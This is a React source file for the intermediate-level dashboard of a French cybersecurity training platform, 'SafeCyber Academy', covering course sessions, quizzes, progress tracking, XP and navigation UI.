function SessionView({ parcours, session, completedCours, coursQuizDone, onMarkCours, onMarkCoursQuiz, onSessionQuiz, onBack, onCoursConsulted, onMiniQuizPersist }) {
  const [activeIdx, setActiveIdx] = useState(0);
  const [showMiniQuiz, setShowMiniQuiz] = useState(false);
  const cours = session.cours[activeIdx];
  const allRead = session.cours.every(c => completedCours.has(c.id));
  const readCount = session.cours.filter(c => completedCours.has(c.id)).length;

  const selectCours = (idx) => { setActiveIdx(idx); setShowMiniQuiz(false); onMarkCours(session.cours[idx].id); onCoursConsulted?.({ courseTitle: session.cours[idx].title, sessionTitle: session.title }); };
  const handleMiniQuizComplete = (payload) => {
    onMarkCoursQuiz(cours.id);
    setShowMiniQuiz(false);
    if (payload?.quiz && payload?.answers) {
      const questions = payload.quiz.map(q => ({ q: q.q, opts: q.opts, a: q.a }));
      const total = questions.length;
      const score = questions.reduce((a, q, i) => a + (payload.answers[i] === q.a ? 1 : 0), 0);
      onMiniQuizPersist?.({ sessionTitle: session.title, courseTitle: cours.title, questions, answersObj: payload.answers, score, total });
    }
  };

  return (
    <div className="au" style={{ maxWidth: 980, margin: "0 auto" }}>
      {/* Breadcrumb */}
      <div style={{ display: "flex", alignItems: "center", gap: 8, marginBottom: 22, fontSize: 12, color: "var(--text3)" }}>
        <button className="btn btn-subtle btn-xs" onClick={onBack} style={{ gap: 5 }}>{Ic.back()} Dashboard</button>
        <span style={{ opacity: .4 }}>/</span>
        <span style={{ color: parcours.color }}>{parcours.emoji} {parcours.title}</span>
        <span style={{ opacity: .4 }}>/</span>
        <span style={{ color: "var(--text2)", fontWeight: 500 }}>{session.title}</span>
      </div>

      <div style={{ display: "grid", gridTemplateColumns: "256px 1fr", gap: 12, alignItems: "start" }}>
        {/* LEFT */}
        <div style={{ display: "flex", flexDirection: "column", gap: 10 }}>
          {/* Session info */}
          <div className="card" style={{ padding: "16px", borderColor: parcours.accentBorder, position: "relative", overflow: "hidden" }}>
            <div style={{ position: "absolute", top: 0, right: 0, width: 100, height: 100, borderRadius: "50%", background: `radial-gradient(circle,${parcours.accentDim},transparent 70%)`, transform: "translate(30px,-30px)", pointerEvents: "none" }} />
            <div style={{ position: "relative" }}>
              <div style={{ display: "flex", alignItems: "center", gap: 10, marginBottom: 10 }}>
                <div style={{ width: 40, height: 40, borderRadius: 10, background: parcours.accentDim, border: `1px solid ${parcours.accentBorder}`, display: "flex", alignItems: "center", justifyContent: "center", fontSize: 18, flexShrink: 0 }}>{parcours.emoji}</div>
                <div>
                  <span className="badge badge-outline" style={{ color: parcours.accent, borderColor: parcours.accentBorder, fontSize: 9, marginBottom: 4, display: "block" }}>{parcours.tag}</span>
                  <div style={{ fontSize: 12.5, fontWeight: 600, color: "var(--text)", lineHeight: 1.3 }}>{session.title}</div>
                </div>
              </div>
              <p style={{ fontSize: 11.5, color: "var(--text3)", lineHeight: 1.55, marginBottom: 10 }}>{session.description}</p>
              <div className="prog prog-sm"><div className="prog-fill" style={{ width: `${Math.round(readCount / session.cours.length * 100)}%`, background: `linear-gradient(90deg,${parcours.accent},${parcours.accent}88)` }} /></div>
              <div style={{ fontSize: 10.5, color: "var(--text3)", marginTop: 5 }}>{readCount}/{session.cours.length} cours consultés</div>
            </div>
          </div>

          {/* Cours list */}
          <div className="card" style={{ padding: "10px 8px" }}>
            <div style={{ fontSize: 9.5, fontWeight: 600, color: "var(--text3)", textTransform: "uppercase", letterSpacing: ".08em", padding: "0 6px", marginBottom: 7 }}>Contenus</div>
            {session.cours.map((c, idx) => {
              const done = completedCours.has(c.id);
              const quizDone = coursQuizDone.has(c.id);
              const isAct = activeIdx === idx;
              return (
                <button key={c.id} className={`ctab ${isAct ? "ct-on" : ""} ${done && !isAct ? "ct-done" : ""}`} onClick={() => selectCours(idx)}>
                  <div style={{ width: 26, height: 26, borderRadius: 7, flexShrink: 0, display: "flex", alignItems: "center", justifyContent: "center", background: quizDone ? "rgba(52,211,153,.1)" : done ? `${parcours.accentDim}` : "rgba(255,255,255,.04)", border: `1px solid ${quizDone ? "rgba(52,211,153,.25)" : done ? parcours.accentBorder : "var(--border)"}`, fontSize: 11 }}>
                    {quizDone ? Ic.check("#34d399", 10) : c.type === "video" ? "▶" : "▤"}
                  </div>
                  <div style={{ flex: 1, minWidth: 0 }}>
                    <div style={{ fontSize: 12, fontWeight: 500, lineHeight: 1.3, overflow: "hidden", textOverflow: "ellipsis", whiteSpace: "nowrap" }}>{c.title}</div>
                    <div style={{ display: "flex", alignItems: "center", gap: 5, marginTop: 2 }}>
                      <span style={{ padding: "1px 5px", borderRadius: 4, fontSize: 9, fontWeight: 600, background: c.type === "video" ? "rgba(248,113,113,.1)" : "rgba(167,139,250,.1)", color: c.type === "video" ? "#f87171" : "var(--accent2)" }}>{c.type === "video" ? "Vidéo" : "Lecture"}</span>
                      <span style={{ fontSize: 10, color: "var(--text3)" }}>{c.duration}</span>
                    </div>
                  </div>
                </button>
              );
            })}
          </div>

          {/* Quiz CTA */}
          {allRead
            ? <button className="btn btn-primary" style={{ justifyContent: "center", borderRadius: 10, fontSize: 13 }} onClick={onSessionQuiz}>Évaluation finale {Ic.arrow()}</button>
            : <div style={{ padding: "10px 12px", borderRadius: 10, background: "rgba(255,255,255,.025)", border: "1px solid var(--border)", fontSize: 11.5, color: "var(--text3)", textAlign: "center" }}>{Ic.lock("var(--text3)", 11)} Consultez tous les cours pour débloquer</div>
          }
        </div>

        {/* RIGHT */}
        <div>
          <div className="card" style={{ overflow: "hidden" }}>
            {/* Header */}
            <div style={{ padding: "18px 22px 14px", borderBottom: "1px solid var(--border)", background: `linear-gradient(135deg,${parcours.accentDim},transparent)`, position: "relative", overflow: "hidden" }}>
              <div style={{ position: "absolute", top: 0, right: 0, width: 160, height: 160, borderRadius: "50%", background: `radial-gradient(circle,${parcours.accentDim},transparent 70%)`, transform: "translate(60px,-60px)", pointerEvents: "none" }} />
              <div style={{ position: "relative" }}>
                <div style={{ display: "flex", alignItems: "flex-start", justifyContent: "space-between", gap: 12 }}>
                  <div>
                    <div style={{ display: "flex", alignItems: "center", gap: 8, marginBottom: 8 }}>
                      <span className="badge badge-outline" style={{ color: parcours.accent, borderColor: parcours.accentBorder, fontSize: 9 }}>{parcours.tag}</span>
                      <span style={{ display: "flex", alignItems: "center", gap: 3, fontSize: 11, color: "var(--text3)" }}>{Ic.clock()} {cours.duration}</span>
                      {completedCours.has(cours.id) && <span style={{ fontSize: 11, color: "#34d399", display: "flex", alignItems: "center", gap: 3 }}>{Ic.check("#34d399")} Consulté</span>}
                      {coursQuizDone.has(cours.id) && <span style={{ fontSize: 11, color: "#34d399" }}>· Quiz ✓</span>}
                    </div>
                    <h2 style={{ fontSize: 17, fontWeight: 600, color: "var(--text)", lineHeight: 1.35 }}>{cours.title}</h2>
                  </div>
                  <div style={{ display: "flex", gap: 6, flexShrink: 0 }}>
                    <button className="btn btn-subtle btn-xs" onClick={() => setActiveIdx(i => Math.max(0, i - 1))} disabled={activeIdx === 0}>{Ic.back()} Préc.</button>
                    <button className="btn btn-subtle btn-xs" onClick={() => selectCours(Math.min(session.cours.length - 1, activeIdx + 1))} disabled={activeIdx === session.cours.length - 1}>Suiv. {Ic.arrow()}</button>
                  </div>
                </div>
              </div>
            </div>

            <div style={{ padding: "22px" }}>
              {/* Content */}
              {cours.type === "video" ? (
                <div style={{ marginBottom: 16 }}>
                  <div className="vid-wrap" style={{ marginBottom: 14 }}>
                    <iframe src={cours.videoUrl} title={cours.title} allowFullScreen allow="accelerometer;autoplay;clipboard-write;encrypted-media;gyroscope;picture-in-picture" />
                  </div>
                  <div style={{ padding: "12px 14px", borderRadius: 9, background: "rgba(248,113,113,.04)", border: "1px solid rgba(248,113,113,.1)" }}>
                    <div style={{ fontSize: 10, fontWeight: 600, color: "#f87171", textTransform: "uppercase", letterSpacing: ".07em", marginBottom: 4 }}>À propos</div>
                    <p style={{ fontSize: 13, color: "var(--text2)", lineHeight: 1.65 }}>{cours.description}</p>
                  </div>
                </div>
              ) : (
                <div style={{ display: "flex", flexDirection: "column", gap: 9, marginBottom: 16 }}>
                  {cours.content.map((block, i) => (
                    <div key={i} className={`cp au d${i + 1}`}>
                      <div style={{ display: "flex", alignItems: "center", gap: 10 }}>
                        <div className="cp-num" style={{ background: parcours.accentDim, border: `1px solid ${parcours.accentBorder}`, color: parcours.accent }}>
                          {String(i + 1).padStart(2, "0")}
                        </div>
                        <span style={{ fontSize: 13, fontWeight: 600, color: "var(--text)" }}>{block.heading}</span>
                      </div>
                      <p style={{ fontSize: 13, color: "var(--text2)", lineHeight: 1.7, paddingLeft: 32 }}>{block.detail || block.body}</p>
                    </div>
                  ))}
                </div>
              )}

              {/* Mark seen */}
              {!completedCours.has(cours.id) && (
                <div style={{ marginBottom: 14 }}>
                  <button className="btn btn-xs" style={{ background: parcours.accentDim, color: parcours.accent, border: `1px solid ${parcours.accentBorder}` }} onClick={() => onMarkCours(cours.id)}>
                    {Ic.check(parcours.accent)} Marquer comme consulté
                  </button>
                </div>
              )}

              {/* Mini quiz */}
              {completedCours.has(cours.id) && !coursQuizDone.has(cours.id) && !showMiniQuiz && (
                <div style={{ padding: "12px 14px", borderRadius: 9, background: "rgba(255,255,255,.02)", border: "1px solid var(--border)", display: "flex", alignItems: "center", justifyContent: "space-between", flexWrap: "wrap", gap: 10, marginBottom: 0 }}>
                  <div>
                    <div style={{ fontSize: 13, fontWeight: 600, color: "var(--text)", marginBottom: 2 }}>Quiz de vérification</div>
                    <div style={{ fontSize: 11.5, color: "var(--text3)" }}>{cours.quiz.length} questions — validez votre compréhension</div>
                  </div>
                  <button className="btn btn-xs btn-primary" onClick={() => setShowMiniQuiz(true)}>Démarrer {Ic.arrow()}</button>
                </div>
              )}
              {showMiniQuiz && !coursQuizDone.has(cours.id) && <MiniQuiz quiz={cours.quiz} accent={parcours.accent} onComplete={handleMiniQuizComplete} />}
              {coursQuizDone.has(cours.id) && (
                <div style={{ padding: "10px 14px", borderRadius: 9, background: "rgba(52,211,153,.05)", border: "1px solid rgba(52,211,153,.18)", display: "flex", alignItems: "center", gap: 9 }}>
                  {Ic.check("#34d399")} <div style={{ fontSize: 13, fontWeight: 500, color: "#34d399" }}>Quiz de cours validé</div>
                </div>
              )}

              {/* Nav bottom */}
              <div style={{ marginTop: 14, paddingTop: 14, borderTop: "1px solid var(--border)", display: "flex", alignItems: "center", justifyContent: "space-between" }}>
                <span style={{ fontSize: 11.5, color: "var(--text3)" }}>Contenu {activeIdx + 1} / {session.cours.length}</span>
                {activeIdx < session.cours.length - 1 && (
                  <button className="btn btn-subtle btn-xs" onClick={() => selectCours(activeIdx + 1)}>Suivant {Ic.arrow()}</button>
                )}
              </div>
            </div>
          </div>
        </div>
      </div>
    </div>
  );
}

/* ══════════════════════════════════════════════════════════════════════════════
   MAIN APP
══════════════════════════════════════════════════════════════════════════════ */
export default function DashboardProIntermediaire({ onNavigateToPro, onNavigate, initialUser }) {
  const [user, setUser] = useState(
    initialUser || (() => {
      try { const s = localStorage.getItem("safecyber_user"); return s ? JSON.parse(s) : { prenom: "", nom: "", email: "", age: "", classe: "" }; } catch { return { prenom: "", nom: "", email: "", age: "", classe: "" }; }
    })()
  );
  const [completedSessions, setCompletedSessions] = useState(new Set());
  const [completedCours, setCompletedCours] = useState(new Set());
  const [coursQuizDone, setCoursQuizDone] = useState(new Set());
  const [view, setView] = useState({ s: "dash", pIdx: null, sessionId: null });
  const [readNotifIds, setReadNotifIds] = useState(new Set());
  const [expandedParcours, setExpandedParcours] = useState(new Set([0]));
  const [showProfile, setShowProfile] = useState(false);
  const [activeNav, setActiveNav] = useState("dash");
  const { enrollInSession, onCoursConsulted, onSessionComplete } = useDashboardBDD({ profil: "PROFESSIONNEL", niveau: "INTERMEDIAIRE" });
  const [backendSessionIdByOrdre, setBackendSessionIdByOrdre] = useState({});

  useEffect(() => {
    api.get("/api/sessions?niveau=INTERMEDIAIRE&profil=PROFESSIONNEL")
      .then(res => {
        const list = Array.isArray(res.data) ? res.data : [];
        const map = {};
        for (const s of list) {
          if (s?.ordre != null && s?.id != null) map[s.ordre] = s.id;
        }
        setBackendSessionIdByOrdre(map);
      })
      .catch(() => {});
  }, []);

  const completedCoursCount = [...completedCours].length;
  const earnedBadgesCount = [1,2,3,5,7,TOTAL_SESSIONS].filter(t => completedSessions.size >= t).length;
  const xp = completedSessions.size * 30 + [...coursQuizDone].length * 5;
  const pct = Math.round(completedSessions.size / TOTAL_SESSIONS * 100);

  const isSessionUnlocked = useCallback((pIdx, sIdx) => {
    if (pIdx === 0 && sIdx === 0) return true;
    if (sIdx === 0) return PARCOURS[pIdx - 1].sessions.some(s => completedSessions.has(s.id));
    return completedSessions.has(PARCOURS[pIdx].sessions[sIdx - 1].id);
  }, [completedSessions]);

  const notifications = useMemo(() => {
    const all = [
      { id: "n0", icon: "🛡️", title: `Bienvenue${user.prenom ? ", " + user.prenom : ""} sur SafeCyber !`, time: "Maintenant", cond: true },
      { id: "n1", icon: "⭐", title: "Commencez votre première session", time: "Il y a 1 min", cond: completedSessions.size === 0 },
      { id: "n2", icon: "🏅", title: "Badge débloqué — Félicitations !", time: "Il y a 2 min", cond: completedSessions.size >= 1 },
      { id: "n3", icon: "🔓", title: "Nouvelle session disponible", time: "Il y a 5 min", cond: completedSessions.size >= 1 },
      { id: "n4", icon: "🏆", title: "Mi-parcours atteint — Continuez !", time: "Il y a 10 min", cond: completedSessions.size >= Math.ceil(TOTAL_SESSIONS / 2) },
    ];
    return all.filter(n => n.cond);
  }, [completedSessions.size]);

  const go = (s, pIdx = null, sessionId = null) => setView({ s, pIdx, sessionId });
  const currentP = view.pIdx !== null ? PARCOURS[view.pIdx] : null;
  const currentS = currentP ? currentP.sessions.find(s => s.id === view.sessionId) : null;

  const flatSessionIndex = useMemo(() => {
    if (!view.sessionId) return -1;
    let idx = 0;
    for (const p of PARCOURS) {
      for (const s of p.sessions) {
        if (s.id === view.sessionId) return idx;
        idx++;
      }
    }
    return -1;
  }, [view.sessionId]);

  useEffect(() => {
    if (view.s !== "session" || flatSessionIndex < 0) return;
    const backendId = backendSessionIdByOrdre?.[flatSessionIndex + 1];
    if (backendId != null) enrollInSession(backendId);
  }, [view.s, view.sessionId, flatSessionIndex, backendSessionIdByOrdre, enrollInSession]);

  const completeSessionQuiz = (payload) => {
    setCompletedSessions(p => { const n = new Set(p); n.add(view.sessionId); return n; });
    go("dash");
    if (payload?.passed && payload?.answers && payload?.allQ) {
      const questions = payload.allQ.map(qq => ({ q: qq.q, opts: qq.opts, a: qq.a }));
      onSessionComplete({
        sessionTitle: `${payload.moduleTitle} — ${payload.sessionTitle}`,
        questions,
        answersObj: payload.answers,
        score: payload.score,
        total: payload.total,
      });
    }
  };
  const markCours = id => setCompletedCours(p => { const n = new Set(p); n.add(id); return n; });
  const markCoursQuiz = id => setCoursQuizDone(p => { const n = new Set(p); n.add(id); return n; });
  const toggleExpand = id => setExpandedParcours(p => { const n = new Set(p); n.has(id) ? n.delete(id) : n.add(id); return n; });

  const nextSession = useMemo(() => {
    for (let pIdx = 0; pIdx < PARCOURS.length; pIdx++)
      for (let sIdx = 0; sIdx < PARCOURS[pIdx].sessions.length; sIdx++)
        if (!completedSessions.has(PARCOURS[pIdx].sessions[sIdx].id) && isSessionUnlocked(pIdx, sIdx))
          return { pIdx, sessionId: PARCOURS[pIdx].sessions[sIdx].id, isFirst: completedSessions.size === 0 };
    return null;
  }, [completedSessions, isSessionUnlocked]);

  const displayName = user.prenom ? `${user.prenom} ${user.nom || ""}`.trim() : (user.email ? user.email.split("@")[0] : "Professionnel");
  const userInitials = user.prenom && user.nom ? `${user.prenom[0]}${user.nom[0]}`.toUpperCase() : user.prenom ? user.prenom.slice(0,2).toUpperCase() : user.email ? user.email.slice(0,2).toUpperCase() : "SC";
  const saveUser = (u) => { setUser(u); try { localStorage.setItem("safecyber_user", JSON.stringify(u)); } catch {} };

  const NAV_ITEMS = [
    { id: "dash", label: "Tableau de bord", icon: Ic.home },
    { id: "sessions", label: "Sessions", icon: Ic.book },
    { id: "modules", label: "Modules", icon: Ic.layers },
    { id: "achievements", label: "Achievements", icon: Ic.trophy },
    { id: "analytiques", label: "Analytiques", icon: Ic.bar },
  ];

  return (
    <>
      <style>{S}</style>

      {showProfile && <ProfileModal user={user} onSave={u => { saveUser(u); setShowProfile(false); }} onClose={() => setShowProfile(false)} />}

      <div className="app">

        {/* ═══ SIDEBAR ═══ */}
        <nav className="sidebar">
          {/* Logo */}
          <div style={{ padding: "18px 16px", borderBottom: "1px solid var(--border)" }}>
            <div style={{ display: "flex", alignItems: "center", gap: 10 }}>
              <div className="logo-mark">{Ic.shield()}</div>
              <div>
                <div style={{ fontSize: 13, fontWeight: 700, color: "var(--text)", letterSpacing: "-.01em" }}>SafeCyber</div>
                <div style={{ fontSize: 10, color: "var(--text3)", marginTop: 1 }}>Academy · Intermédiaire</div>
              </div>
            </div>
          </div>

          <div style={{ flex: 1, overflowY: "auto", padding: "6px 0" }}>
            {/* Nav */}
            <div className="nav-section-label">Général</div>
            {NAV_ITEMS.map(({ id, label, icon: Icon }) => (
              <div key={id} className={`nav-link ${activeNav === id ? "active" : ""}`}
                onClick={() => { setActiveNav(id); go("dash"); }}>
                {Icon(activeNav === id ? "var(--accent)" : "currentColor")} {label}
              </div>
            ))}

            <div className="sep" style={{ margin: "10px 14px" }} />

            {/* Parcours */}
            <div className="nav-section-label">Parcours</div>
            {PARCOURS.map((p, pIdx) => {
              const pUnlocked = pIdx === 0 || PARCOURS[pIdx - 1].sessions.some(s => completedSessions.has(s.id));
              const exp = expandedParcours.has(p.id);
              const pDone = p.sessions.every(s => completedSessions.has(s.id));
              return (
                <div key={p.id}>
                  <div className="nav-link" style={{ opacity: pUnlocked ? 1 : .35, cursor: pUnlocked ? "pointer" : "not-allowed" }} onClick={() => pUnlocked && toggleExpand(p.id)}>
                    <span style={{ fontSize: 14, color: pUnlocked ? p.accent : "var(--text3)", flexShrink: 0 }}>{pUnlocked ? p.emoji : "🔒"}</span>
                    <span style={{ flex: 1, overflow: "hidden", textOverflow: "ellipsis", fontSize: 12.5 }}>{p.title}</span>
                    <span className="mono" style={{ fontSize: 10, color: "var(--text3)" }}>{p.sessions.filter(s => completedSessions.has(s.id)).length}/{p.sessions.length}</span>
                    {pDone ? Ic.check("#34d399", 11) : pUnlocked ? Ic.chevron(exp ? "up" : "down", "var(--text3)", 11) : null}
                  </div>
                  {exp && pUnlocked && p.sessions.map((sess, sIdx) => {
                    const sDone = completedSessions.has(sess.id);
                    const sUnlocked = isSessionUnlocked(pIdx, sIdx);
                    const isAct = view.sessionId === sess.id;
                    return (
                      <div key={sess.id} className={`nav-sub ${isAct ? "active" : ""}`}
                        style={{ opacity: sUnlocked ? 1 : .4, cursor: sUnlocked ? "pointer" : "not-allowed" }}
                        onClick={() => sUnlocked && go("session", pIdx, sess.id)}>
                        <span style={{ fontSize: 11, flexShrink: 0 }}>{sDone ? Ic.check("#34d399", 10) : sUnlocked ? "▸" : Ic.lock("var(--text3)", 10)}</span>
                        <span style={{ overflow: "hidden", textOverflow: "ellipsis", whiteSpace: "nowrap", flex: 1 }}>{sess.title}</span>
                        <span className="mono" style={{ fontSize: 9, color: "var(--text3)", flexShrink: 0 }}>{sess.cours.length}c</span>
                      </div>
                    );
                  })}
                </div>
              );
            })}
          </div>

          {/* ─── Navigation niveaux ─── */}
          <div style={{ padding: "8px 8px 0" }}>
            <div className="nav-section-label" style={{ padding: "0 6px", marginBottom: 6 }}>Mes niveaux</div>
            {[
              { label: "Débutant", emoji: "🌱", route: "/DashboardProDebutant", color: "#22d3ee" },
              { label: "Intermédiaire", emoji: "⚡", route: null, color: "#a78bfa" },
              { label: "Expert", emoji: "🔥", route: "/DashboardProExpert", color: "#f87171" },
            ].map(({ label, emoji, route, color }) => {
              const isCur = !route;
              const isLocked = label === "Expert" && completedSessions.size < TOTAL_SESSIONS;
              return (
                <div key={label}
                  onClick={() => { if (!isCur && !isLocked && onNavigate) onNavigate(route); }}
                  style={{ display: "flex", alignItems: "center", gap: 8, padding: "7px 10px", borderRadius: 7, marginBottom: 2, cursor: isCur || isLocked ? "default" : "pointer", background: isCur ? "rgba(167,139,250,0.08)" : "transparent", border: isCur ? "1px solid rgba(167,139,250,0.18)" : "1px solid transparent", opacity: isLocked ? 0.4 : 1, transition: "all .14s" }}
                  onMouseEnter={e => { if (!isCur && !isLocked) e.currentTarget.style.background = "var(--surface3)"; }}
                  onMouseLeave={e => { e.currentTarget.style.background = isCur ? "rgba(167,139,250,0.08)" : "transparent"; }}>
                  <span style={{ fontSize: 13 }}>{isLocked ? "🔒" : emoji}</span>
                  <span style={{ flex: 1, fontSize: 12.5, fontWeight: isCur ? 600 : 400, color: isCur ? color : "var(--text2)" }}>{label}</span>
                  {isCur && <span style={{ fontSize: 9, fontWeight: 700, color, padding: "1px 6px", borderRadius: 99, background: "rgba(167,139,250,0.1)", border: "1px solid rgba(167,139,250,0.2)" }}>Actuel</span>}
                  {!isCur && !isLocked && Ic.arrow(color, 11)}
                  {isLocked && <span style={{ fontSize: 9, color: "var(--text3)" }}>Verrouillé</span>}
                </div>
              );
            })}
          </div>
          <div className="sep" style={{ margin: "8px 14px" }} />

          {/* Profile bottom */}
          <div style={{ padding: "12px 14px", borderTop: "1px solid var(--border)" }}>
            <div style={{ display: "flex", alignItems: "center", gap: 9, padding: "9px 10px", borderRadius: 9, background: "rgba(255,255,255,.04)", cursor: "pointer", transition: "background .15s" }}
              onClick={() => setShowProfile(true)}
              onMouseEnter={e => e.currentTarget.style.background = "rgba(255,255,255,.07)"}
              onMouseLeave={e => e.currentTarget.style.background = "rgba(255,255,255,.04)"}>
              <div style={{ width: 30, height: 30, borderRadius: "50%", background: "linear-gradient(135deg,var(--accent),var(--accent2))", display: "flex", alignItems: "center", justifyContent: "center", flexShrink: 0, fontSize: 11, fontWeight: 700, color: "var(--bg)", letterSpacing: ".03em" }}>
                {userInitials}
              </div>
              <div style={{ flex: 1, minWidth: 0 }}>
                <div style={{ fontSize: 12.5, fontWeight: 600, color: "var(--text)", overflow: "hidden", textOverflow: "ellipsis", whiteSpace: "nowrap" }}>{displayName}</div>
                <div style={{ fontSize: 10, color: "var(--text3)", display: "flex", alignItems: "center", gap: 4 }}>
                  {Ic.star("#fbbf24")} <span style={{ color: "#fbbf24", fontWeight: 500 }}>{xp}</span> XP
                </div>
              </div>
              {Ic.edit("var(--text3)", 12)}
            </div>
          </div>
        </nav>

        {/* ═══ CONTENT ═══ */}
        <div className="content-area">
          {/* Topbar */}
          <header className="topbar">
            <div style={{ display: "flex", alignItems: "center", gap: 8 }}>
              {view.s !== "dash" && <button className="btn btn-subtle btn-xs" style={{ marginRight: 4 }} onClick={() => go("dash")}>{Ic.back()}</button>}
              <div>
                <span style={{ fontSize: 14, fontWeight: 600, color: "var(--text)" }}>
                  {view.s === "dash" && "Tableau de bord — Niveau Intermédiaire"}
                  {view.s === "session" && currentS?.title}
                  {view.s === "sessquiz" && `Évaluation — ${currentS?.title}`}
                </span>
                {view.s === "dash" && <span style={{ fontSize: 12, color: "var(--text3)", marginLeft: 10 }}>{completedSessions.size}/{TOTAL_SESSIONS} sessions complétées</span>}
              </div>
            </div>
            <div style={{ display: "flex", alignItems: "center", gap: 8 }}>
              {/* Progression pill */}
              <div style={{ padding: "5px 12px", borderRadius: 6, background: "rgba(34,211,238,.07)", border: "1px solid rgba(34,211,238,.14)", fontSize: 12, fontWeight: 600, color: "var(--accent)" }}>{pct}%</div>
              {/* XP pill */}
              <div style={{ padding: "5px 12px", borderRadius: 6, background: "rgba(251,191,36,.06)", border: "1px solid rgba(251,191,36,.14)", fontSize: 12, fontWeight: 600, color: "#fbbf24", display: "flex", alignItems: "center", gap: 5 }}>
                {Ic.star("#fbbf24")} {xp} XP
              </div>
              {/* Notif bell */}
              <NotifBell
                notifications={notifications}
                readIds={readNotifIds}
                onMarkRead={id => setReadNotifIds(s => new Set([...s, id]))}
                onMarkAllRead={() => setReadNotifIds(new Set(notifications.map(n => n.id)))}
              />
              {/* User dropdown */}
              <UserDropdown user={user} onEditProfile={() => setShowProfile(true)} onLogout={() => { try { localStorage.removeItem("safecyber_user"); } catch {} if (onNavigate) onNavigate("/login"); else setUser({ prenom: "", nom: "", email: "", age: "", classe: "" }); }} />
            </div>
          </header>

          {/* ═══ PAGE ═══ */}
          <main className="page">

            {/* ─── DASHBOARD ─── */}
            {view.s === "dash" && (
              <>
                {/* KPI */}
                <div className="au" style={{ display: "grid", gridTemplateColumns: "repeat(4,1fr)", gap: 12, marginBottom: 22 }}>
                  {[
                    { l: "Sessions complétées", v: completedSessions.size, sub: `/ ${TOTAL_SESSIONS}`, c: "var(--accent)", d: "d1" },
                    { l: "Progression", v: `${pct}%`, sub: "du parcours", c: "var(--accent2)", d: "d2" },
                    { l: "XP accumulés", v: xp, sub: `/ ${TOTAL_XP + TOTAL_COURS * 5} XP`, c: "#fbbf24", d: "d3" },
                    { l: "Cours consultés", v: completedCoursCount, sub: `/ ${TOTAL_COURS} cours`, c: "#34d399", d: "d4" },
                  ].map(({ l, v, sub, c, d }) => (
                    <div key={l} className={`card hoverable ${d}`} style={{ padding: "18px 20px" }}>
                      <div className="kpi-label">{l}</div>
                      <div className="mono kpi-value" style={{ color: c }}>{v}</div>
                      <div className="kpi-sub">{sub}</div>
                    </div>
                  ))}
                </div>

                {/* Progress track */}
                <div className="card au d2" style={{ padding: "20px 22px", marginBottom: 18 }}>
                  <div style={{ display: "flex", justifyContent: "space-between", alignItems: "flex-end", marginBottom: 12 }}>
                    <div>
                      <div style={{ fontSize: 13, fontWeight: 600, color: "var(--text)", marginBottom: 3 }}>Progression du parcours</div>
                      <div style={{ fontSize: 12, color: "var(--text3)" }}>Chaque session se déverrouille après validation de la précédente</div>
                    </div>
                    <div className="mono" style={{ fontSize: 22, fontWeight: 300, color: "var(--accent)" }}>{pct}%</div>
                  </div>
                  <div className="prog" style={{ marginBottom: 16 }}><div className="prog-fill" style={{ width: `${pct}%` }} /></div>
                  <div style={{ display: "flex", justifyContent: "space-between", gap: 8 }}>
                    {PARCOURS.map((p, pIdx) => {
                      const pUnlocked = pIdx === 0 || PARCOURS[pIdx - 1].sessions.some(s => completedSessions.has(s.id));
                      const pDone = p.sessions.every(s => completedSessions.has(s.id));
                      const pCur = pUnlocked && !pDone;
                      return (
                        <div key={p.id} style={{ flex: 1, display: "flex", flexDirection: "column", alignItems: "center", gap: 6, cursor: pUnlocked ? "pointer" : "default" }} onClick={() => pUnlocked && go("session", pIdx, p.sessions[0].id)}>
                          <div style={{ width: 32, height: 32, borderRadius: "50%", background: pDone ? "rgba(52,211,153,.1)" : pCur ? p.accentDim : "rgba(255,255,255,.04)", border: `1.5px solid ${pDone ? "rgba(52,211,153,.4)" : pCur ? p.accentBorder : "var(--border)"}`, display: "flex", alignItems: "center", justifyContent: "center", fontSize: 14, transition: "all .35s" }}>
                            {pDone ? Ic.check("#34d399", 11) : <span style={{ color: pUnlocked ? p.accent : "var(--text3)" }}>{pUnlocked ? p.emoji : "🔒"}</span>}
                          </div>
                          <div style={{ fontSize: 9.5, color: pDone ? "#34d399" : pCur ? p.accent : "var(--text3)", fontWeight: pDone || pCur ? 600 : 400, textAlign: "center", maxWidth: 60, overflow: "hidden", textOverflow: "ellipsis", whiteSpace: "nowrap" }}>
                            {p.title.split(" ").slice(0, 2).join(" ")}
                          </div>
                        </div>
                      );
                    })}
                  </div>
                </div>

                {/* Hero banner */}
                {nextSession && (
                  <div className="card au d3" style={{ padding: "18px 22px", marginBottom: 18, borderColor: "rgba(34,211,238,.12)", background: "rgba(34,211,238,.03)", display: "flex", alignItems: "center", justifyContent: "space-between", flexWrap: "wrap", gap: 12 }}>
                    <div>
                      <div style={{ fontSize: 13, fontWeight: 600, color: "var(--text)", marginBottom: 3 }}>
                        {completedSessions.size === 0 ? "Commencez votre formation" : "Reprenez votre progression"}
                      </div>
                      <div style={{ fontSize: 12, color: "var(--text3)" }}>
                        {PARCOURS[nextSession.pIdx].title} — {PARCOURS[nextSession.pIdx].sessions.find(s => s.id === nextSession.sessionId)?.title}
                      </div>
                    </div>
                    <button className="btn btn-primary btn-sm" onClick={() => go("session", nextSession.pIdx, nextSession.sessionId)}>
                      {completedSessions.size === 0 ? "Démarrer" : "Continuer"} {Ic.arrow()}
                    </button>
                  </div>
                )}

                {/* Sessions grid */}
                <div style={{ fontSize: 10, fontWeight: 600, letterSpacing: ".08em", textTransform: "uppercase", color: "var(--text3)", marginBottom: 12 }}>
                  Sessions de formation
                </div>
                <div style={{ display: "grid", gridTemplateColumns: "repeat(2,1fr)", gap: 12 }}>
                  {PARCOURS.map((p, pIdx) =>
                    p.sessions.map((sess, sIdx) => {
                      const sUnlocked = isSessionUnlocked(pIdx, sIdx);
                      const sDone = completedSessions.has(sess.id);
                      const coursRead = sess.cours.filter(c => completedCours.has(c.id)).length;
                      const quizzed = sess.cours.filter(c => coursQuizDone.has(c.id)).length;
                      const cpct = Math.round(coursRead / sess.cours.length * 100);
                      const isCur = sUnlocked && !sDone;

                      return (
                        <div key={sess.id}
                          className={`module-card ${!sUnlocked ? "locked" : ""} au d${(sIdx % 4) + 1}`}
                          style={{ borderColor: sDone ? "rgba(52,211,153,.18)" : isCur ? p.accentBorder : "var(--border)" }}
                          onClick={() => sUnlocked && go("session", pIdx, sess.id)}>

                          <div className="card-glow" style={{ background: p.accent }} />

                          <div style={{ position: "relative" }}>
                            <div style={{ display: "flex", justifyContent: "space-between", alignItems: "flex-start", marginBottom: 12 }}>
                              <div style={{ display: "flex", alignItems: "center", gap: 10 }}>
